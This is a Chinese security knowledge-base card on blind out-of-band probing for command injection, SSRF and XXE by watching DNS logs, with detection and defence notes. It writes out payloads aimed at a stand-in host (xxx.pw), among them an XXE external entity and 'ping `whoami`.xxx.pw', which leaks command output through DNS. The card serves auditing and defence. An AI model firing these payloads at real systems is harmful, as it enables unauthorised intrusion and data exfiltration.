---
id: code-analysis-vuln-discovery-http-blind-dns-probe-ssrf-xxe-cmdi
title: 动态代码审计的 HTTP 盲攻击：向输入点塞带外部域名的 payload（ping -c 1 xxx.pw / url=http://xxx.pw / XXE SYSTEM http://xxxx.pw/text.txt），看 DNS 记录有没有解析即可判定命令执行/SSRF/XXE（含隐藏的定时任务）
type: scenario
domain: code-analysis
path: code-analysis/vuln-discovery
technique: http-blind-dns-probe-ssrf-xxe-cmdi
tags:
- code-analysis
- vuln-discovery
- dynamic-analysis
- dns
- oob
- ssrf
- xxe
- command-execution
- blind
cve: []
severity: low
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1435
  verified_at: '2026-12-20T18:40:50+08:00'
  notes: 已对照原文核对：ping -c 1 xxx.pw / url=http://xxx.pw / XXE SYSTEM http://xxxx.pw/text.txt 三类 payload、DNS 记录命中（img 12 ping `whoami`.xxx.pw 与 请求 http://xxx.pw）、防火墙后内网服务示意图（img 11）、定时任务延迟命中均与原文一致；未复现
url: /docs/code-analysis/vuln-discovery/code-analysis-vuln-discovery-http-blind-dns-probe-ssrf-xxe-cmdi/
draft: false
kb_aliases:
- HTTP 盲攻击
- DNS 记录盲测
- ping -c 1 xxx.pw 探测
- url=http://xxx.pw SSRF 探测
- XXE SYSTEM 外部实体 DNS 探测
- 动态审计 DNS 日志
- 出网探测找漏洞
- DNSLog 盲打
---

## 一句话结论

动态代码审计时，对疑似会出网/执行命令的输入点构造「让目标解析外部域名」的 payload——命令执行用 `ping -c 1 xxx.pw`、SSRF 用 `url=http://xxx.pw`、XXE 用 `<!ENTITY xxe SYSTEM "http://xxxx.pw/text.txt">`——再看 DNS 记录里有没有对应解析（如 `ping \`whoami\`.xxx.pw`、请求 http://xxx.pw 的记录）；有解析就说明代码真的执行了命令 / 发了请求 / 解析了外部实体，可据此找出 SSRF、XXE、命令执行以及藏得较深的定时计划任务里的漏洞。

## 原理

- **HTTP 盲攻击 = 不回显也能探测**：payload 不依赖响应正文，只要让目标去解析一个审计者可观测的域名，DNS 记录有查询即成立（img 12 的 DNS 记录表：时间 + 域名，注释里可见 `ping \`whoami\`.xxx.pw` 与「请求 http://xxx.pw」）。
- **三类常见形式（原文）**：
  - 命令执行：`Ping –c 1 xxx.pw`（拼进命令后由系统执行 ping，ping 先做 DNS 解析）；
  - SSRF：`url=http://xxx.pw`（让服务端去请求外部域名）；
  - XXE：外部实体 SYSTEM 指向 http 资源：
    ```xml
    <?xml version="1.0" encoding="utf-8"?>
    <!DOCTYPE xdsec [
    <!ELEMENT methodname ANY >
    <!ENTITY xxe SYSTEM "http://xxxx.pw/text.txt" >]>
    <methodcall>
    <methodname>&xxe;</methodname>
    </methodcall>
    ```
- **为什么用 DNS**：SSRF 可越过防火墙（原文 img 11：只放行 80/443 的防火墙后是内网服务如 Elasticsearch、Kibana、Memcached、Redis、MongoDB）去探测内网；而域名解析由 DNS 侧记录，审计者无需目标回连端口即可确认「请求已发出/命令已执行」；对命令注入，能出网解析即证明命令执行成功。
- **隐藏定时任务**：原文指出有些漏洞在定时计划任务里、触发有延迟，DNS 记录同样能留下命中证据（投放后过一段时间再查）。
- **批量**：把多种域名 payload 放进 Burp Intruder 的 payload 列表统一投放（见关联的 fuzz 卡）。

## 触发条件

- 动态审计/黑盒测试中可对输入点发任意 payload（且有出口流量）；
- 目标主机能解析外网/被审计者可控的域名，或审计者能查看对应 DNS 服务器/递归解析日志（DNSLog 平台、自建权威 DNS、企业 DNS 日志）；
- 输入确实流入命令执行 / URL 请求 / XML 解析（或延迟的定时任务）。

## 利用步骤

1. 准备可观测域名（自建权威 DNS、企业 DNS 日志或 DNSLog 平台），确认能看查询记录。
2. 对每个疑似输入点分别投放三类 payload：`ping -c 1 <mark>.xxx.pw`（命令注入）、`url=http://xxx.pw`（SSRF）、带 `SYSTEM "http://xxxx.pw/text.txt"` 的 XXE XML。
3. 在 DNS 记录里查对应子域名的解析（img 12：域名列出现 `ping \`whoami\`.xxx.pw`、`xxx.pw`）。
4. 命中即确认漏洞类别（命令执行 / SSRF / XXE）；对可疑的定时任务/延迟流程，投放后等待再查 DNS。
5. 进一步带数据：命令注入可把命令输出嵌进子域名（如 `ping \`whoami\`.xxx.pw`），从 DNS 记录读出结果。

## PoC

无 PoC（原文为示意图与 DNS 记录截图）。原文 payload 形式：

```text
# 命令执行
Ping -c 1 xxx.pw
# 期望 DNS 记录里出现：ping `whoami`.xxx.pw

# SSRF
url=http://xxx.pw
# 期望 DNS 记录里出现：请求 http://xxx.pw

# XXE
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE xdsec [
<!ELEMENT methodname ANY >
<!ENTITY xxe SYSTEM "http://xxxx.pw/text.txt" >]>
<methodcall>
<methodname>&xxe;</methodname>
</methodcall>
```

## 变体与关联

- 同文其他动态审计观测手段：[[code-analysis-dynamic-tracing-python-path-module-hijack-fcn-hook-args-log]]、[[code-analysis-dynamic-tracing-auditd-path-rule-file-op-audit]]、[[code-analysis-dynamic-tracing-db-general-log-grep-error-sqli-discovery]]、[[code-analysis-vuln-discovery-burp-intruder-fuzz-multi-log-aggregation-audit]]。
- 库内同类盲测/外带卡：[[web-generic-ssrf-blind-canary-sidechannel-internal-host-discovery]]、[[web-generic-ssrf-blind-scheme-probe-oob-nc-banner]]、[[web-generic-command-injection-blind-exfil-dns-numbered-chunks]]、[[web-generic-xxe-jhsoft-addressimportpub-loadxml-dnslog]]。
- 变体：用 HTTP/FTP/ICMP 外带替代 DNS；用 Burp Collaborator / DNSLog 平台看记录；把命令输出编码进子域名分片回传；对延迟触发的计划任务用长 TTL 监测。
- 边界：原文未给域名平台与具体日志采集方式；「xxx.pw」为占位域名，实际要换成自控域名。

## 检测与防御

- 检测：DNS 查询日志里出现含反引号/`$()`/命令串的异常子域名（如 `ping \`whoami\`.xxx.pw`）；Web 访问日志出现带外部域名的 ping/url 参数；XXE 外部实体请求特征。
- 防御：限制服务器出网与 DNS（走受控解析器并记录）；禁用 XML 外部实体；对命令拼接输入做白名单/参数化；定时任务脚本同样做输入校验；出网流量审计告警。
- 备注：这是审计/攻击方视角的探测方法，防守方反过来也能用同一套 DNS 日志发现试探。
